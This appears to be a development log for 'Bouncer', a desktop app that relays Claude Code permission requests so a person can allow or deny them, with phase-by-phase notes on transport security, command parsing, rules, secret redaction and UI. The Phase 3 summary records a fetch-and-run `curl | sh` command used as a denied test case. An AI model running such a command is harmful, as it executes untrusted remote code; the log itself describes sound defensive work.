- Risky actions are flagged, never auto-denied, in the MVP.
- Lowest supported Claude Code version: **2.1.139** (Phase 1 audit).
- Scope (2026-10-02): Phases 5–8 (character, chat via local `claude -p`, file
  drop, music) added after the security core; packaging is Phase 9. None starts
  before Phase 4 is merged.

## Phase summaries

### Phase 7 summary (2026-10-16)

- Roadmap d, file drop (#50): drop a file on the island and Bouncer says
  what it is and what looks risky, from its own checks, with no AI and
  nothing sent: what it really is from its bytes, name tricks, script lines
  (paths never resolved), a zip's list (never unpacked), a shortcut's target,
  Windows' signature check, where it was downloaded from, SHA-256. Never
  "safe"; always "can be wrong · you decide"; unsigned downloads get an
  amber caution.
- "Is this safe to run?" shows exactly what would go to the locked chat
  (the name only, never the folder) and sends only on Send; "Ask about it"
  attaches it to one chat message.
- Bouncer catches the file, gulps, then looks wary or curious; refusals get
  a shake.
- Found on the way: a window created hidden never takes drops (now created
  visible, off-screen); today's build was already safe from a drop
  navigating the island (WebView2 refused it), and the island now refuses
  any page but its own.
- Tests: 270+ Rust, 119 frontend; TESTS F1–F17 (180 scenarios); hand check
  6 passed. Release: v0.9.0.

(Added as each phase passes Verify.)

### Setup summary (2026-10-01)

Toolchain already present: git 2.51.2, Node 24.11.0, rustc/cargo 1.99.0
(stable-x86_64-pc-windows-msvc) with clippy and rustfmt, winget 1.29, WebView2
154.0. Nothing needed installing. `git init -b main`; repo-local identity
`Charan <177669994+charanp11@users.noreply.github.com>`.

### Phase 0 summary (2026-10-01)

- Repo: github.com/charanp11/bouncer-app, public. Crates `bouncer-relay` (binary
  `bouncer-hook`, no dependencies yet), `bouncer-core` (empty), `bouncer-app` (Tauri
  2.12 shell). Frontend: Vite 8 + TypeScript 7, no UI framework.
- The Tauri shell has the CSP from the audit, a looser `devCsp` for dev only (Vite
  injects styles and uses an HMR websocket), `freezePrototype`, no plugins, no
  commands, an empty command allow-list in `build.rs`, and one capability for
  `main` with no permissions. Vite listens on `127.0.0.1:1420` only.
- CI (`ci.yml`): fmt, clippy `-D warnings` and tests on Windows and macOS (the
  frontend is built first); `cargo deny check`, `npm audit` and gitleaks on Linux.
  `advisories.yml` runs `cargo deny check advisories` every Monday. Actions pinned to
  SHAs; `permissions: contents: read`; checkout without persisted credentials.
- GitHub: private vulnerability reporting, Dependabot alerts and security fixes,
  read-only default Actions token, Actions can't approve PRs, rebase-merge only,
  branches deleted after merge. `main` protection: PR required (0 approvals), the
  five CI checks required (bound to GitHub Actions) and up to date, linear history,
  no force push or deletion, admins included.
- Tests: 1 (the relay prints nothing and exits 0), passing locally and in CI on
  both OSes.
- Notes: the repo was recreated once to drop a line from early history. Dependabot
  version updates and the weekly advisories job only start once their files are on
  `main`; run `advisories.yml` once by hand after the merge. cargo-deny warns about
  duplicate crate versions from Tauri's tree (allowed as warnings).

### Phase 1 summary (2026-10-02)

- `bouncer-hook` (relay): reads one hook event (≤ 1 MB, else dropped whole),
  drops `tool_response` / `transcript_path`, forwards it as one JSON line. All
  blocking work, stdin included, runs on a worker under a 2 s budget, extended to
  110 s only for `PermissionRequest`. Prints only for an exact `allow` / `deny`
  from a same-user app. Dependencies: `serde_json`, plus `windows-sys` on Windows.
- Transport: Windows named pipe `\.\pipe\bouncer-<SID>` with a protected
  user-only DACL, `FIRST_PIPE_INSTANCE`, remote clients rejected, SID checked on
  both ends. macOS: socket in `$TMPDIR/bouncer-<uid>/` (`0700`, owner and mode
  checked), `getpeereid` on both ends.
- `bouncer-core`: `Event` (agent, session, project, kind, tool, input, time); the
  `ipc` server; `hooks` install/uninstall logic and the `bouncer` CLI. The app
  starts the server and answers nothing yet (every request falls back to the
  terminal). `examples/answer.rs` is a console stand-in used for manual checks.
- `bouncer install-hooks` / `uninstall-hooks`: exec-form hooks for eight events,
  diff, `y` required, dated backup, atomic rename, key order kept.
- Lowest supported Claude Code: 2.1.139.
- Tests: 35 (relay 17, core 18), green locally and in CI on Windows and macOS.
  Fixtures: 12 events from Claude Code 2.1.143 (incl. two real
  `PermissionRequest`s; nine were first mislabeled 2.1.287, fixed after review)
  and 10 from 2.1.287 (incl. one `PermissionRequest`), added after review.
- Checked by hand: playground session allowed a Write through Bouncer; unanswered
  requests fell back to the terminal prompt; `git status` (already allowed by
  Claude Code) fired only `PreToolUse`; the live pipe's DACL read back user-only.
- Denied by hand: a real Write denied through Bouncer showed "Denied in Bouncer /
  Denied by PermissionRequest hook" and the file wasn't created.
- Not done by hand: a second Windows/macOS account trying to connect (no second
  account; DACL and peer checks reviewed instead); the macOS socket was exercised
  only by CI.
- Note for Phase 3: in Claude Code's `auto` permission mode, Claude Code approves
  many actions itself and no `PermissionRequest` fires; Bouncer only sees them
  through `PreToolUse`.
- Dependabot alert #1 (glib < 0.20, GHSA-wrw7-89jp-8q8g): reaches us only through
  Tauri's Linux GTK stack; not compiled for Windows or macOS. Dismissed as
  "vulnerable code is not used".

### Phase 2 summary (2026-10-02)

- Review follow-ups from PR #2 first: `BOUNCER_ENDPOINT` debug/test only (CI
  checks release); backups keep the original's permissions; macOS socket in
  `~/Library/Application Support/Bouncer/`; `CLAUDE_CONFIG_DIR` tested and an
  empty value refused; fixtures relabelled by their real recording version
  (nine were 2.1.143, not 2.1.287) with a test tying names to recordings; a
  counting race in two relay tests fixed.
- `bouncer-core::approvals`: the desk. FIFO queue across sessions; random
  128-bit single-use request IDs (std only); 100 s wait under the relay's shared
  110 s budget; Allow refused within 600 ms; pause releases everything to the
  terminal; sessions with folder, current step and state; agent text made
  visible-safe (controls, ANSI, bidi, zero-width, tag characters).
- The island (Tauri): undecorated, always on top, no taskbar entry, never takes
  focus (`focusable: false`); hidden / pill / open; sizes itself to its content;
  draggable, remembers its spot, stays on screen, crosses monitors. Approval card
  with full command, "1 of N", Deny / Allow once (arms after 600 ms). Five
  commands only (`subscribe`, `decide`, `expand`, `drag`, `fit`); no plugins; CSP
  unchanged. Tray: Pause / Resume (grey icon + tooltip) and Quit.
- New dependency: `@tauri-apps/api` 2.12.1 (approved). Tauri `tray-icon` feature
  on (no new crates).
- Tests: 55 (relay 21, core 30, app 4), green locally and in CI on Windows and
  macOS. Fixtures: 12 from Claude Code 2.1.143, 11 from 2.1.287.
- Checked by hand (Charan, Windows, two monitors; Claude Code 2.1.287): real
  allow, deny and timeout-to-terminal from the island; three sessions with a
  queue; focus never left the app being typed in; hostile text inert; tray pause
  / resume / quit; drag, corners, taskbar recovery, monitor crossing.
- Not done by hand: macOS (no Mac this phase; CI builds and tests only); screen
  reader / keyboard access (Phase 5).
- Visual design is deliberately bare; the final design comes as an HTML
  prototype in `design/prototype/`.

### Phase 3 summary (2026-10-03)

- `bouncer-core::shell`: a POSIX shell parser for Bash tool commands (words,
  quotes, escapes, comments, compound operators, redirections). Anything it
  can't be sure about is an issue that blocks auto-allow: substitutions,
  variables, grouping, heredocs, `NAME=value`, unterminated or dangling input.
- PowerShell (Claude Code's tool on Windows): only plain commands (ASCII
  letters, digits, space, `. \ / : - _`) can be auto-allowed; the program
  matches ignoring case, only against existing rules; every risk check runs.
- `bouncer-core::rules`: `rules.toml` (`toml` 1.1.6, parse only) in
  `%APPDATA%\Bouncer` / `~/Library/Application Support/Bouncer`, written with
  defaults in observe mode. Strict: 64 KB cap, unknown keys, wrong types,
  unknown tools and non-plain commands refused with the line number; refused
  too if anyone else can write the file or its folder (owner + mode on macOS,
  owner + DACL on Windows) or it's a link. Any refusal falls back to the
  built-in rules in observe mode and shows in the island. Rules can be scoped
  (`exact`, `path`, `project`, compared fully resolved).
- `bouncer-core::check`: every command part must match a rule, every path
  (arguments, `--opt=value`, `-Opt:value`, redirections, tool paths, globs)
  must resolve inside the session's project (symlinks followed, `..` applied
  like the OS); root or home as the project never auto-allows. Twelve risk
  reasons joined into one sentence; risky requests are never auto-allowed or
  offered.
- Desk: auto mode answers what a rule allows (pill flash, rail tag
  "auto-allowed by rule"); observe mode adds "Would auto-allow" to the card;
  `always(id)` (sixth command) adds the backend's own exact, project-scoped
  rule, then allows; the rules file is checked every 2 s and changes or errors
  reach the island; `AskUserQuestion` / `ExitPlanMode` are never answered and
  the session shows "Needs you · question in the terminal". Paused answers
  nothing, rules included.
- Island: Risky request, Auto-allowed and Always allow built to the prototype
  (v0.4 for Always allow, committed in this PR); observe note, rules notice
  and red "rules" badge reuse its card, badge and box styles.
- Request IDs: 128 bits from `getrandom` 0.4; no ID → no card (terminal asks).
- New dependencies: `toml` 1.1.6 (approved), `getrandom` 0.4.3 (requested);
  both were already in `Cargo.lock`.
- Tests: 102 Rust (relay 22, core 75, app 5) + 11 frontend. Case tables: 214
  Bash rows, 91 PowerShell rows, 32 tool rows, scoped-rule and recorded-request
  tests; fuzzing: 5,000 generated Bash commands, 5,000 random strings and
  5,000 generated PowerShell commands.
- Checked by hand (Charan, Claude Code 2.1.288, Windows playground): a real
  `cargo check` auto-allowed; a real `curl | sh` flagged Risky and denied; the rules-file error badge and line
  number; "Always allow" end to end. Found and fixed through those runs:
  PowerShell commands, the over-broad "Bouncer's own rules" flag, questions
  shown as Allow/Deny cards.
- Not done by hand: macOS (CI only).
- Plan additions (Charan): an observe/auto switch in the island (Phase 5) and
  a model picker for chat (Phase 6).

### Phase 4 summary (2026-10-03)

- `bouncer-core::activity`: the local activity log. JSON Lines, one file per
  UTC day, in `history/` next to `rules.toml`; owner-only, refused when
  anyone else can write the file or folder; one event per line, bad lines
  skipped; 10 MB per day, then a quiet note in the island; 30-day retention;
  "Wipe history" in the tray. Only the app writes it; no new dependency
  (Charan chose JSON Lines over SQLite).
- Stored: time, session, folder, hook kind, tool, step label (first command
  line, 200 characters), the path for edit tools, and how a request ended.
  Never outputs, file contents, prompts, notification text or URLs.
- `bouncer-core::redact`: six families (private keys, URL passwords, 24
  token prefixes, secret-named assignments / flags / headers, Bearer and
  Basic, long random-looking runs), run on every field before writing; the
  whole command and paths are redacted before the label is made.
- `bouncer-core::away`: OS idle time (`GetLastInputInfo`, CoreGraphics);
  10+ idle minutes and then input opens the island on "While you were away"
  (files changed, commands, auto-allowed, asked you, where it got stuck, the
  sessions), built to the prototype; × drops it. No new IPC command.
- Sessions that never end drop off after 30 min (4 h when waiting on you);
  never while a card is up.
- Test speed: fuzz tests run 500 rounds locally, 5,000 in CI; the local
  suite takes about 30 s. CI's check job is capped at 30 min.
- Tests: 122 Rust tests on Windows (129 with the macOS-only ones; relay
  23, core 101, app 5) + 11 frontend; green locally and in CI on Windows and
  macOS. Fixtures: a fake-secret table (built at run time) and a 30-minute
  two-session span.
- Checked by hand (Charan, Claude Code 2.1.288, Windows): away summary with
  and without a stuck request, closing, redaction in the real file, folder
  permissions, wipe. Found: Claude Code now runs read-only commands like
  `hostname` without a permission request, so they never reach Bouncer.
- Not done by hand: the 30-minute session drop-off (unit test); macOS (see
  "Mac checks for Phase 9").
- Next: a separate `ci: macos smoke test` PR (Charan), then Phase 5.

### Phase 5a summary (2026-10-03)

- Bouncer moves from code: `motion.ts` (no DOM) is a fixed-step physics body
  (1/240 s steps, frames clamped to 50 ms) with gravity, squash 0.84 and
  stretch 1.12 to the spec's 9-unit, 900 ms jump; `ball.ts` writes it into
  the prototype's SVG as transforms. One Motion survives re-renders, so a
  rebuilt island no longer restarts him.
- Seven moods from "Meet Bouncer": idle breathes ~10 s then holds still,
  working jumps, needs you hops twice every 1.6 s with "!", risky turns red
  and puffs up, done cheers when a session finishes (working → idle), paused
  sleeps, dance is drawn (Phase 8 triggers it). Launch greeting: he drops in
  and bounces ("Bouncer · at the door", 2.5 s); never over a card, the paused
  pill or an open island.
- The shades are the eyes (Charan): the face looks toward the cursor from
  the page's own mouse events (no backend feed), blinks every 8–12 s as two
  repaints; a click squashes him without opening the island, four quick
  clicks make him dizzy.
- Frames run only while something moves; none when hidden, settled or with
  OS reduced motion (no bounce, breathing, tracking or blink then).
- `redact.rs`: JSON secret values end at an unescaped quote, so nothing
  after `\"` leaks (run-time fake-secret tests).
- Tests: 123 Rust + 28 frontend (motion 12, mood 4), green locally; gitleaks
  rules checked on every added line.
- Checked in the app (see Verify above): idle CPU, card arming / focus /
  overlap, reduced motion, moods.
- Not checked by hand yet (Charan): the feel of looking, squish and dizzy
  with a real mouse in the island; a real Claude Code session; macOS.

### Phase 5b summary (2026-10-04)

- Settings screen (prototype v0.8–v0.10 first): Size (100 / 112 / 125%,
  Medium default), Sound, Auto-allow, Wipe history (confirm, armed), the
  rules file path, hook status ("installed" / "not installed: run bouncer
  install-hooks"; install stays in the CLI until the Phase 9 installer).
  Opened from a cog in the session list or the tray ("Settings…").
- Preferences in `preferences.json` next to `rules.toml`, read with the
  rules file's checks, written atomically, known values only.
- One island scale for everything, capped at 40% of the screen's width and
  the work area's height; Settings compact enough for a 768-px screen.
- Observe / auto switch: `rules::set_mode` rewrites only the mode line and
  checks the read-back; turning auto on asks (focus on Cancel, Esc cancels,
  Enter never, armed 600 ms).
- Three generated sounds (needs you, risky, done), one at a time, repeats
  within 2 s dropped, none while paused or muted; the audio context is
  suspended after each.
- Keyboard access only when opened on purpose (tray "Open Bouncer" /
  "Settings…", the cog): Tab stays in the island, Enter never presses an
  armed button, Space works once armed, a new card focuses its Deny, Esc
  gives the keyboard back; losing focus makes the window non-focusable
  again. Screen readers get one short sentence per event (a separate live
  region) instead of the whole island.
- Contrast fixed to ≥ 4.5:1 (faint text, line numbers, risky badge).
- Fixed on the way: a queued card could arm behind the Allowed / Denied
  message.
- Tests: 133 Rust + 36 frontend, green locally.
- Needs Charan by hand: tray items and real OS focus, Narrator reading
  order, the sounds by ear, Settings on his screen.

### Phase 5d summary (2026-10-06)

- Listen-and-pick board in the prototype first (v0.13 → v0.15): 17
  club-bouncer sounds made in code, three styles cut to Soft (default) and
  Playful after Charan's first listen, three wipe options; every sound a
  keep, the broom "swish" picked.
- The app plays exactly those recipes (checked against the prototype's,
  part by part). Soft keeps needs you and risky buzzy and 5 dB above the rest.
- Six sounds on by default (launch, needs you, risky, done, tool failed,
  welcome back); Settings has style, volume and one switch per sound, saved
  in `preferences.json`.
- `PostToolUseFailure`: installed with the other hooks (diff, confirm,
  uninstall), a real 2.1.291 fixture, the error text dropped in the relay,
  "failed" in the log and the island, Esc doesn't count.
- Rules: one sound at a time (alarms cut lighter ones), 2-s repeat drop,
  nothing while paused but the snore, "yo!" at launch whenever Sound is
  on (reduced motion too), the audio context suspended between sounds;
  idle CPU unchanged.
- Tests: 150 Rust + 51 frontend, green locally.
- Needs Charan: listening in the app, pause / resume from the tray, macOS.

### Phase 5c summary (2026-10-04)

- Prototype v0.11 first (approved): the morph, the window order, peek on
  hover, the ticker, a "Show window" / "Slow ×4" / "Reduced motion" demo.
- The island morphs with one Web Animation (width, height, radius, color,
  and the 8-px drop from the strip): 320 ms spring growing, 200 ms ease-out
  closing. Growing, the window is asked for the bigger size first and the
  island waits (150 ms at most); closing, the window shrinks after. Two
  window resizes per change instead of one per frame. The 8-px top gap is
  inside the window now, so the island grows out of the screen's top edge.
- A card is never animated, nothing morphs while one is in front, and its
  600 ms arm starts when the window holds the whole card (was: when drawn).
  The content "rise" plays only when growing (it replayed on every
  re-render, cards included).
- `+N −M` on the working pill (Edit, MultiEdit summed; Write `+N`); the
  activity log stores the two numbers, never the text.
- `line_ops` treats an edit over 1,000,000 table cells as a whole
  replacement (memory ≤ 4 MB).
- Reduced motion: no morph, no rise, one-step resize.
- Fixed on the way: the pill flashed between a decision and its "Allowed /
  Denied" message.
- Tests: 137 Rust + 41 frontend, green locally.
- Needs Charan by hand: the feel of the motion on his screen (and peek on
  hover with a real mouse); macOS.
- After review (Charan): fixed the strip flicker on hover and the code
  pane's lines laid out side by side; peek delay 200 ms. Known: a one-frame
  sideways jump when the island's width changes, fixed next in "Island
  window region".
